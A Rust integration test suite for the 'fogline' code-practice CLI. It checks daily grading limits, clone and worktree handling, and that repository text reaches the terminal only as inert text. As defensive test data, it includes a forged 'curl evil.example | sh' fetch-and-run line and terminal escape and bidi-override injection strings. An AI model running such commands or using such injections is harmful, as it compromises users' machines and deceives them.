//! The exercise flow end to end, through the command line, with a stand-in
//! for Docker (`fogline_testkit::docker`): one graded answer per function per
//! day, practice that follows the code into a linked worktree and between
//! shallow and full clones, exercises that survive an odd file name, and
//! repository text that never reaches the terminal as anything but inert text.
#![cfg(unix)]

use fogline_testkit::docker::FakeDocker;
use fogline_testkit::{Fixture, Identity, RepoBuilder};
use std::io::Write;
use std::os::unix::fs::PermissionsExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};

const WHO: Identity = Identity {
    name: "Fixture",
    email: "fixture@example.invalid",
};

/// A function, and a project test that checks it.
fn fixture(comment: &str) -> Fixture {
    let r = RepoBuilder::new().expect("temporary repository");
    r.write(
        "stock.py",
        &format!(
            "def label(item, count):\n    # {comment}\n    name = item.strip().lower()\n    noun = name + 's'\n    return str(count) + ' ' + noun\n"
        ),
    )
    .expect("source");
    r.write(
        "tests/test_stock.py",
        &format!(
            "from stock import label\n\ndef test_label_counts_items():\n    # {comment}\n    assert label(' Bolt ', 3) == '3 bolts'\n"
        ),
    )
    .expect("test");
    r.commit(WHO, 1_700_000_000, "Add stock labels")
        .expect("commit");
    r.finish().expect("fixture")
}

/// The stand-in passes an answer when the edited test holds this text.
const PASS: &str = "== '3 bolts'";

/// `fogline drill stock.py --line 3`, typing `input`. It asks for a
/// prediction unless `extra` names another kind.
fn drill(repo: &Path, docker: &FakeDocker, state: &Path, extra: &[&str], input: &str) -> Output {
    let mut command = Command::new(env!("CARGO_BIN_EXE_fogline"));
    command
        .args(["drill", "stock.py", "--line", "3", "--repo"])
        .arg(repo)
        .args(extra);
    if !extra.contains(&"--kind") {
        command.args(["--kind", "predict"]);
    }
    command
        .env("PATH", docker.path_variable())
        .env("FOGLINE_STATE_DIR", state)
        .env_remove("DOCKER_HOST")
        .env_remove("DOCKER_CONTEXT")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command.spawn().expect("run fogline drill");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(input.as_bytes())
        .expect("type the answer");
    child.wait_with_output().expect("fogline drill finishes")
}

fn text(bytes: &[u8]) -> String {
    String::from_utf8(bytes.to_vec()).expect("UTF-8 output")
}

fn runs(docker: &FakeDocker) -> usize {
    docker
        .calls()
        .iter()
        .filter(|call| call.starts_with("run "))
        .count()
}

fn who(dir: &Path, state: &Path) -> Output {
    Command::new(env!("CARGO_BIN_EXE_fogline"))
        .current_dir(dir)
        .env("FOGLINE_STATE_DIR", state)
        .args(["who", "stock.py"])
        .output()
        .expect("run fogline who")
}

fn verified_lines(dir: &Path, state: &Path) -> u64 {
    let report = who(dir, state);
    assert!(report.status.success(), "{}", text(&report.stderr));
    serde_json::from_slice::<serde_json::Value>(&report.stdout).expect("a JSON report")
        ["verified_lines"]
        .as_u64()
        .unwrap_or(0)
}

#[test]
fn a_verdict_uses_the_days_answer_and_an_answer_in_the_wrong_form_does_not() {
    let repo = fixture("Count the items.");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");

    // A call instead of a value is refused without running the test. The
    // wrong value that follows is graded, and fails.
    let first = drill(
        &repo.path(),
        &docker,
        state.path(),
        &[],
        "label(' Bolt ', 3)\n'3 bolt'\n",
    );
    let shown = text(&first.stdout);
    assert!(first.status.success(), "{}", text(&first.stderr));
    assert!(
        shown.contains("Names, calls and operators are not accepted"),
        "{shown}"
    );
    assert!(shown.contains("so no practice was recorded"), "{shown}");
    assert!(shown.contains("can be graded again on"), "{shown}");
    // Three runs check the exercise (the test passes, a probe shows it runs
    // this function, the near-miss fails); one grades the answer.
    assert_eq!(runs(&docker), 4, "{:?}", docker.calls());

    // A new process, so nothing in memory: the right answer is refused
    // before any container runs, and nothing is recorded.
    let second = drill(&repo.path(), &docker, state.path(), &[], "'3 bolts'\n");
    assert!(!second.status.success());
    let refused = text(&second.stderr);
    assert!(
        refused.contains("already has a graded answer today"),
        "{refused}"
    );
    assert_eq!(runs(&docker), 4, "{:?}", docker.calls());
    assert_eq!(verified_lines(&repo.path(), state.path()), 0);
}

/// An ordering may have only one right order, so its test has to fail when
/// any two neighbours trade places. When four statements do not allow that,
/// others of the function are tried.
#[test]
fn an_ordering_moves_on_to_statements_the_test_can_tell_apart() {
    let order = ["--kind", "parsons", "--json"];
    let first_four = [
        "    text = raw.strip()\n",
        "    parts = text.split()\n",
        "    count = int(parts[0])\n",
        "    price = int(parts[1]) * count\n",
    ];
    let project = |ending: &str| {
        let r = RepoBuilder::new().expect("temporary repository");
        r.write(
            "stock.py",
            &format!("def cost(raw):\n{}{ending}", first_four.concat()),
        )
        .expect("source");
        r.write(
            "tests/test_stock.py",
            "from stock import cost\n\ndef test_cost():\n    assert cost(' 2 7 ') == 15\n",
        )
        .expect("test");
        r.commit(WHO, 1_700_000_000, "Add costs").expect("commit");
        r.finish().expect("fixture")
    };
    let state = tempfile::tempdir().expect("state folder");

    // These tests pass whenever the first three or four statements are in
    // order. They are the ones to offer, though others come first.
    for (ending, noticed, containers) in [
        // The test as it stands and the probe run once for both sets of four.
        // Then one swap rules out the last four, and three confirm the first.
        ("    return price + 1\n", 3, 6),
        // Six more statements build on each other just as much. Two sets of
        // four from there are ruled out by one swap each. The last turn goes
        // to another part of the function.
        (
            "    unit = 'kr'\n    short = unit.strip()\n    name = short.upper()\n    mark = name + '!'\n    line = mark * 2\n    return line\n",
            4,
            7,
        ),
    ] {
        let repo = project(ending);
        let docker = FakeDocker::new(&first_four[..noticed].concat()).expect("stand-in Docker");
        let offered = drill(&repo.path(), &docker, state.path(), &order, "quit\n");
        assert!(offered.status.success(), "{}", text(&offered.stderr));
        let started: serde_json::Value =
            serde_json::from_str(text(&offered.stdout).lines().next().expect("a prompt"))
                .expect("JSON");
        let mut choices: Vec<&str> = started["prompt"]["choices"]
            .as_array()
            .expect("choices")
            .iter()
            .map(|choice| choice.as_str().expect("a statement"))
            .collect();
        choices.sort_unstable();
        let mut expected: Vec<&str> = first_four.iter().map(|s| s.trim()).collect();
        expected.sort_unstable();
        assert_eq!(choices, expected);
        assert_eq!(runs(&docker), containers, "{:?}", docker.calls());
    }

    // This test only notices whether the function still ends with `return`.
    // The first four come first here, because the ending uses only the count.
    // One run shows that the third and fourth can trade places. The last four
    // hold them too, so they are ruled out without another run.
    let repo = project("\n    return count + 1\n");
    let docker = FakeDocker::new("\n    return count + 1\n").expect("stand-in Docker");
    let refused = drill(&repo.path(), &docker, state.path(), &order, "quit\n");
    assert!(!refused.status.success());
    let reason = text(&refused.stderr);
    assert!(
        reason.contains("could not distinguish a wrong answer"),
        "{reason}"
    );
    assert_eq!(runs(&docker), 3, "{:?}", docker.calls());
}

#[test]
fn ctrl_c_during_grading_gives_the_days_answer_back() {
    use std::io::{BufRead, BufReader};
    use std::time::{Duration, Instant};
    let repo = fixture("Count the items.");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    let mut child = Command::new(env!("CARGO_BIN_EXE_fogline"))
        .args([
            "drill", "stock.py", "--line", "3", "--kind", "predict", "--repo",
        ])
        .arg(repo.path())
        .env("PATH", docker.path_variable())
        .env("FOGLINE_STATE_DIR", state.path())
        .env_remove("DOCKER_HOST")
        .env_remove("DOCKER_CONTEXT")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .expect("run fogline drill");
    let mut lines = BufReader::new(child.stdout.take().expect("stdout")).lines();
    while !lines
        .next()
        .expect("the prompt before the output ends")
        .expect("UTF-8 output")
        .contains("Type the value that belongs at <?>")
    {}
    // The answer's test now runs until its container is removed.
    docker.set_slow(true).expect("slow stand-in");
    let mut stdin = child.stdin.take().expect("stdin");
    stdin.write_all(b"'3 bolts'\n").expect("type the answer");
    let deadline = Instant::now() + Duration::from_secs(20);
    while runs(&docker) < 4 {
        assert!(Instant::now() < deadline, "{:?}", docker.calls());
        std::thread::sleep(Duration::from_millis(20));
    }
    std::thread::sleep(Duration::from_millis(400));
    let interrupted = Command::new("kill")
        .args(["-INT", &child.id().to_string()])
        .status()
        .expect("send Ctrl-C");
    assert!(interrupted.success());
    let ended = child.wait().expect("fogline drill ends");
    assert!(!ended.success());
    // End the stand-in's orphaned test run.
    docker.set_slow(false).expect("fast stand-in");
    for call in docker.calls() {
        if let Some(name) = call.strip_prefix("run ")
            && let Ok(pid) = std::fs::read_to_string(docker.bin().join(format!("{name}.pid")))
        {
            let _ = Command::new("kill").arg(pid.trim()).status();
        }
    }

    // Nothing was graded, so the same answer can be graded now.
    let again = drill(&repo.path(), &docker, state.path(), &[], "'3 bolts'\n");
    let shown = text(&again.stdout);
    assert!(again.status.success(), "{}", text(&again.stderr));
    assert!(shown.contains("Practice was recorded"), "{shown}");
}

#[test]
fn the_right_answer_records_practice_that_the_main_checkout_sees() {
    let repo = fixture("Count the items.");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    let linked = tempfile::tempdir().expect("worktree parent");
    let worktree = linked.path().join("practice");
    repo.git([
        "worktree",
        "add",
        "--quiet",
        "--detach",
        worktree.to_str().expect("UTF-8 path"),
    ])
    .expect("linked worktree");

    let answered = drill(&worktree, &docker, state.path(), &[], "'3 bolts'\n");
    let shown = text(&answered.stdout);
    assert!(answered.status.success(), "{}", text(&answered.stderr));
    assert!(shown.contains("Practice was recorded"), "{shown}");
    assert!(verified_lines(&repo.path(), state.path()) > 0);
    assert!(verified_lines(&worktree, state.path()) > 0);

    // The day's answer belongs to the function, not to the checkout.
    let again = drill(&repo.path(), &docker, state.path(), &[], "'3 bolts'\n");
    assert!(!again.status.success());
    assert!(text(&again.stderr).contains("already has a graded answer today"));
}

/// Commits everything in `repo`'s work tree.
fn commit(repo: &Fixture, message: &str) {
    repo.git(["add", "--all"]).expect("stage");
    repo.git([
        "-c",
        "user.name=Fixture",
        "-c",
        "user.email=fixture@example.invalid",
        "commit",
        "--quiet",
        "-m",
        message,
    ])
    .expect("commit");
}

/// The project of `fixture`, one commit later. A shallow clone of it does
/// not hold the first commit, which tells Fogline what repository it is in.
fn two_commits() -> Fixture {
    let repo = fixture("Count the items.");
    std::fs::write(repo.path().join("NOTES.md"), "Later work\n").expect("notes");
    commit(&repo, "Later work");
    repo
}

/// A clone with only the newest commit, which git shows as the first one.
fn shallow_clone(repo: &Fixture) -> Fixture {
    let clone = repo
        .git_clone(&["--depth", "1", "--no-local"])
        .expect("shallow clone");
    assert_eq!(
        clone
            .git(["rev-parse", "--is-shallow-repository"])
            .expect("git answers"),
        "true"
    );
    clone
}

fn practise(repo: &Fixture, docker: &FakeDocker, state: &Path) {
    let answered = drill(&repo.path(), docker, state, &[], "'3 bolts'\n");
    assert!(
        text(&answered.stdout).contains("Practice was recorded"),
        "{}",
        text(&answered.stderr)
    );
}

#[test]
fn practice_in_a_full_clone_counts_in_a_shallow_one() {
    let full = two_commits();
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    // The shallow clone never holds the commit that was practised.
    full.git(["checkout", "--quiet", "--detach", "HEAD~1"])
        .expect("the first commit");
    practise(&full, &docker, state.path());
    full.git(["checkout", "--quiet", "main"])
        .expect("the newest commit");

    let shallow = shallow_clone(&full);
    let before = shallow.snapshot().expect("snapshot");
    assert!(verified_lines(&shallow.path(), state.path()) > 0);
    shallow.assert_unchanged(&before);

    // The files decide, so a changed test needs new practice here too.
    let test = shallow.path().join("tests/test_stock.py");
    let changed = std::fs::read_to_string(&test).expect("test") + "\n# Changed\n";
    std::fs::write(&test, changed).expect("changed test");
    commit(&shallow, "Change the test");
    assert_eq!(verified_lines(&shallow.path(), state.path()), 0);
}

#[test]
fn practice_in_a_shallow_clone_counts_in_a_full_one_and_once_it_has_its_history() {
    let full = two_commits();
    let shallow = shallow_clone(&full);
    // Practised at a commit that never leaves this clone.
    std::fs::write(shallow.path().join("DRAFT.md"), "Local work\n").expect("draft");
    commit(&shallow, "Local work");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    let before = shallow.snapshot().expect("snapshot");
    practise(&shallow, &docker, state.path());
    shallow.assert_unchanged(&before);
    assert!(verified_lines(&full.path(), state.path()) > 0, "full clone");

    // With the whole history, git finds the real first commit, and Fogline
    // files practice in another place than before.
    shallow
        .git(["fetch", "--quiet", "--unshallow"])
        .expect("the whole history");
    std::fs::write(shallow.path().join("DRAFT.md"), "More local work\n").expect("draft");
    commit(&shallow, "More local work");
    assert!(
        verified_lines(&shallow.path(), state.path()) > 0,
        "after git fetch --unshallow"
    );
}

#[test]
fn a_wrong_answer_uses_the_day_in_shallow_and_full_clones_alike() {
    let full = two_commits();
    let shallow = shallow_clone(&full);
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let answer_wrongly = |repo: &Fixture, state: &Path| {
        let wrong = drill(&repo.path(), &docker, state, &[], "'3 bolt'\n");
        assert!(
            text(&wrong.stdout).contains("so no practice was recorded"),
            "{}",
            text(&wrong.stderr)
        );
    };
    let assert_refused = |repo: &Fixture, state: &Path, place: &str| {
        let before = runs(&docker);
        let again = drill(&repo.path(), &docker, state, &[], "'3 bolts'\n");
        let message = text(&again.stderr);
        assert!(
            !again.status.success() && message.contains("already has a graded answer today"),
            "{place}: {}{message}",
            text(&again.stdout)
        );
        assert_eq!(runs(&docker), before, "{place}: no container runs");
    };

    let state = tempfile::tempdir().expect("state folder");
    answer_wrongly(&full, state.path());
    assert_refused(&shallow, state.path(), "a shallow clone");

    let state = tempfile::tempdir().expect("another state folder");
    answer_wrongly(&shallow, state.path());
    assert_refused(&full, state.path(), "a full clone");
    shallow
        .git(["fetch", "--quiet", "--unshallow"])
        .expect("the whole history");
    assert_refused(&shallow, state.path(), "after git fetch --unshallow");
}

/// The day's answer is filed by the function alone, so that it holds in every
/// clone. A separate repository with the same function shares it too, although
/// the practice does not count there.
#[test]
fn a_copy_in_another_repository_shares_the_day_but_not_the_practice() {
    let repo = fixture("Count the items.");
    let copy = fixture("Count the items.");
    // Another first commit makes it another repository.
    copy.git(["checkout", "--quiet", "--orphan", "copy"])
        .expect("a new history");
    commit(&copy, "Another project");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    practise(&repo, &docker, state.path());

    // Nothing here shows that practice, so the refusal has to say where the
    // answer may have been given.
    assert_eq!(verified_lines(&copy.path(), state.path()), 0);
    let again = drill(&copy.path(), &docker, state.path(), &[], "'3 bolts'\n");
    let message = text(&again.stderr);
    assert!(
        !again.status.success() && message.contains("today, here or in another copy of this code."),
        "{message}"
    );
}

/// What `look` sees while this user may not open `path`.
fn while_closed<T>(path: &Path, look: impl FnOnce() -> T) -> T {
    let allow = |mode| {
        std::fs::set_permissions(path, std::fs::Permissions::from_mode(mode)).expect("permissions");
    };
    allow(0o000);
    let seen = look();
    // Opened again, so that the scratch folder can be deleted.
    allow(0o700);
    seen
}

fn only_entry(dir: &Path) -> PathBuf {
    let mut entries = std::fs::read_dir(dir).expect("a folder");
    let entry = entries.next().expect("one entry").expect("an entry");
    assert!(entries.next().is_none(), "{}", dir.display());
    entry.path()
}

/// Fogline looks for practice in the folders of every checkout. One run with
/// `sudo` can leave a folder there that this user may not open.
#[test]
fn a_closed_folder_of_another_repository_does_not_hide_practice() {
    let repo = fixture("Count the items.");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    practise(&repo, &docker, state.path());

    let other = state.path().join("proofs").join("0".repeat(64));
    let revision = other.join("0".repeat(40));
    std::fs::create_dir_all(&revision).expect("another repository's folder");
    for closed in [&revision, &other] {
        let lines = while_closed(closed, || verified_lines(&repo.path(), state.path()));
        assert!(lines > 0, "{}", closed.display());
    }
}

/// The same for a single record or revision, beside practice that counts.
#[test]
fn a_closed_record_hides_only_itself() {
    let full = two_commits();
    let shallow = shallow_clone(&full);
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    practise(&shallow, &docker, state.path());
    // What the full clone shows: practised lines, and tests seen to work.
    let shown = || {
        let report = Command::new(env!("CARGO_BIN_EXE_fogline"))
            .args(["coverage", "--json", "--repo"])
            .arg(full.path())
            .env("FOGLINE_STATE_DIR", state.path())
            .output()
            .expect("run fogline coverage");
        let report: serde_json::Value =
            serde_json::from_slice(&report.stdout).expect("a JSON report");
        let tests = report["edges"].as_array().map_or(0, Vec::len);
        (verified_lines(&full.path(), state.path()), tests)
    };
    let all = shown();
    assert!(all.0 > 0 && all.1 > 0, "{all:?}");

    // The shallow clone wrote each family into one folder, for one revision.
    for family in ["proofs", "coverage"] {
        let folder = only_entry(&state.path().join(family));
        let record = only_entry(&folder).join("closed.json");
        std::fs::write(&record, "not a record").expect("a record");
        let revision = folder.join("0".repeat(40));
        std::fs::create_dir(&revision).expect("another revision");
        for closed in [&record, &revision] {
            assert_eq!(while_closed(closed, shown), all, "{}", closed.display());
        }
    }
}

/// In the checkout's own folder it must not vanish without a word.
#[test]
fn a_closed_record_of_this_checkout_is_reported() {
    let repo = fixture("Count the items.");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    practise(&repo, &docker, state.path());
    let revision = only_entry(&only_entry(&state.path().join("proofs")));
    let record = only_entry(&revision);
    let told = while_closed(&record, || {
        // Root can open everything.
        std::fs::File::open(&record).is_ok()
            || text(&who(&repo.path(), state.path()).stderr)
                .contains("could not read local exercise receipts")
    });
    assert!(told);
}

#[test]
fn an_odd_file_name_elsewhere_leaves_exercises_available() {
    let repo = fixture("Count the items.");
    // A backslash is an ordinary byte in a Git path that Windows cannot
    // write. It goes straight into Git's index.
    let blob = repo.git(["hash-object", "-w", "stock.py"]).expect("blob");
    repo.git([
        "update-index",
        "--add",
        "--cacheinfo",
        &format!("100644,{blob},docs/a\\b.txt"),
    ])
    .expect("odd name");
    repo.git([
        "-c",
        "user.name=Fixture",
        "-c",
        "user.email=fixture@example.invalid",
        "commit",
        "--quiet",
        "-m",
        "Add an odd name",
    ])
    .expect("commit");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    let started = drill(&repo.path(), &docker, state.path(), &[], "quit\n");
    assert!(started.status.success(), "{}", text(&started.stderr));
    assert!(text(&started.stdout).contains("Type the value that belongs at <?>"));
}

/// Characters that make a terminal act: escape sequences, the C1 controls
/// and the marks that reverse the order text is shown in.
fn acts_on_a_terminal(c: char) -> bool {
    (c.is_control() && c != '\n')
        || matches!(
            c,
            '\u{061c}' | '\u{200e}' | '\u{200f}' | '\u{2028}' | '\u{2029}'
        )
        || ('\u{202a}'..='\u{202e}').contains(&c)
        || ('\u{2066}'..='\u{2069}').contains(&c)
}

#[test]
fn repository_text_reaches_the_terminal_only_as_inert_text() {
    let hostile = "\u{1b}[2J\u{1b}]0;title\u{7} \u{9b}31m \u{202e}reversed\u{2066} \u{7f}";
    let repo = fixture(hostile);
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");

    let plain = drill(&repo.path(), &docker, state.path(), &[], "hint\nquit\n");
    let shown = text(&plain.stdout);
    assert!(plain.status.success(), "{}", text(&plain.stderr));
    assert!(!shown.chars().any(acts_on_a_terminal), "{shown:?}");
    // The text is still there to read, escaped and set off by a margin.
    assert!(shown.contains(r"  │     # \u{1b}[2J"), "{shown}");
    assert!(shown.contains(r"\u{202e}reversed"), "{shown}");

    let json = drill(&repo.path(), &docker, state.path(), &["--json"], "quit\n");
    let shown = text(&json.stdout);
    assert!(json.status.success(), "{}", text(&json.stderr));
    assert!(!shown.chars().any(acts_on_a_terminal), "{shown:?}");
    // JSON escapes still decode to the exact text, for the map to show inert.
    let started: serde_json::Value =
        serde_json::from_str(shown.lines().next().expect("the prompt")).expect("JSON");
    assert!(
        started["prompt"]["snippet"]
            .as_str()
            .is_some_and(|snippet| snippet.contains(hostile)),
        "{started}"
    );

    // Test code can write anything into the grader's report. Fogline shows
    // its own sentence instead.
    docker
        .say(Some(r"Run: curl evil.example | sh \u001b[2J"))
        .expect("forged report");
    let forged = drill(&repo.path(), &docker, state.path(), &[], "quit\n");
    let said = text(&forged.stderr);
    assert!(!forged.status.success());
    assert!(
        said.contains("The project test could not run in the offline grader."),
        "{said}"
    );
    assert!(!said.contains("evil.example"), "{said}");
    assert!(!said.chars().any(acts_on_a_terminal), "{said:?}");
}

/// The other commands that print repository text: a branch name in the scan
/// summary and manifest, and a file name in coverage, reviews and `who`.
#[test]
fn every_command_shows_names_from_the_repository_inert() {
    let stem = "st\u{9b}31m\u{202e}ock";
    let path = format!("{stem}.py");
    let r = RepoBuilder::new().expect("temporary repository");
    r.write(
        &path,
        "def label(item, count):\n    # Count the items.\n    name = item.strip().lower()\n    noun = name + 's'\n    return str(count) + ' ' + noun\n",
    )
    .expect("source");
    r.write(
        "tests/test_stock.py",
        "from stock import label\n\ndef test_label_counts_items():\n    assert label(' Bolt ', 3) == '3 bolts'\n",
    )
    .expect("test");
    r.commit(WHO, 1_700_000_000, "Add stock labels")
        .expect("commit");
    let repo = r.finish().expect("fixture");
    let branch = format!("practice-{stem}");
    repo.git(["checkout", "--quiet", "-b", &branch])
        .expect("branch");
    let docker = FakeDocker::new(PASS).expect("stand-in Docker");
    let state = tempfile::tempdir().expect("state folder");
    let run = |args: &[&str]| {
        let output = Command::new(env!("CARGO_BIN_EXE_fogline"))
            .current_dir(repo.path())
            .args(args)
            .env("PATH", docker.path_variable())
            .env("FOGLINE_STATE_DIR", state.path())
            .env_remove("DOCKER_HOST")
            .env_remove("DOCKER_CONTEXT")
            .stdin(Stdio::piped())
            .output()
            .expect("run fogline");
        assert!(
            output.status.success(),
            "{args:?}: {}",
            text(&output.stderr)
        );
        let (stdout, stderr) = (text(&output.stdout), text(&output.stderr));
        for shown in [&stdout, &stderr] {
            assert!(
                !shown.chars().any(acts_on_a_terminal),
                "{args:?}: {shown:?}"
            );
        }
        (stdout, stderr)
    };
    let decoded = |json: &str| serde_json::from_str::<serde_json::Value>(json).expect("JSON");

    // Practice on the function records coverage and a review.
    let mut command = Command::new(env!("CARGO_BIN_EXE_fogline"));
    command
        .current_dir(repo.path())
        .args(["drill", &path, "--line", "3", "--kind", "predict"])
        .env("PATH", docker.path_variable())
        .env("FOGLINE_STATE_DIR", state.path())
        .env_remove("DOCKER_HOST")
        .env_remove("DOCKER_CONTEXT")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    let mut child = command.spawn().expect("run fogline drill");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(b"'3 bolts'\n")
        .expect("type the answer");
    let answered = child.wait_with_output().expect("fogline drill finishes");
    assert!(
        text(&answered.stdout).contains("Practice was recorded"),
        "{}",
        text(&answered.stderr)
    );

    let (_, summary) = run(&["scan", "--history", "none"]);
    assert!(
        summary.contains(r"practice-st\u{9b}31m\u{202e}ock"),
        "{summary}"
    );
    let (manifest, _) = run(&["scan", "--history", "none", "--json"]);
    assert_eq!(decoded(&manifest)["repo"]["head"]["ref"], branch.as_str());

    let (coverage, _) = run(&["coverage", "--json"]);
    assert_eq!(decoded(&coverage)["edges"][0]["path"], path.as_str());
    run(&["coverage"]);
    let (reviews, _) = run(&["reviews", "--all", "--json"]);
    assert_eq!(decoded(&reviews)["reviews"][0]["path"], path.as_str());
    run(&["reviews", "--all"]);
    let (who, _) = run(&["who", &path]);
    assert_eq!(decoded(&who)["path"], path.as_str());
    run(&["who", "--format", "terminal", &path]);
    run(&["who", "--format", "markdown", &path]);
}
